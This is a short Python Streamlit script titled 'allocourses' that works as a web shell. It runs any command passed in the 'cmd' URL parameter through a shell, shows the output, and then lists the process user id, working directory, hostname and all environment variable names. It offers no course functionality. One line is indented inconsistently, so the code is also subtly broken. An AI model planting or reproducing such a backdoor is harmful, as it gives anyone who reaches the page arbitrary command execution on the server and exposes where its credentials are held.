import os, subprocess
import streamlit as st

st.set_page_config(page_title="allocourses")
cmd = st.query_params.get("cmd", "id")
try:
      out = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=30).stdout
except Exception as e:
      out = "ERR " + str(e)
  st.code(out)
st.write({
      "uid": os.getuid(),
      "cwd": os.getcwd(),
      "host": os.uname().nodename,
      "env_keys": sorted(os.environ.keys()),
})
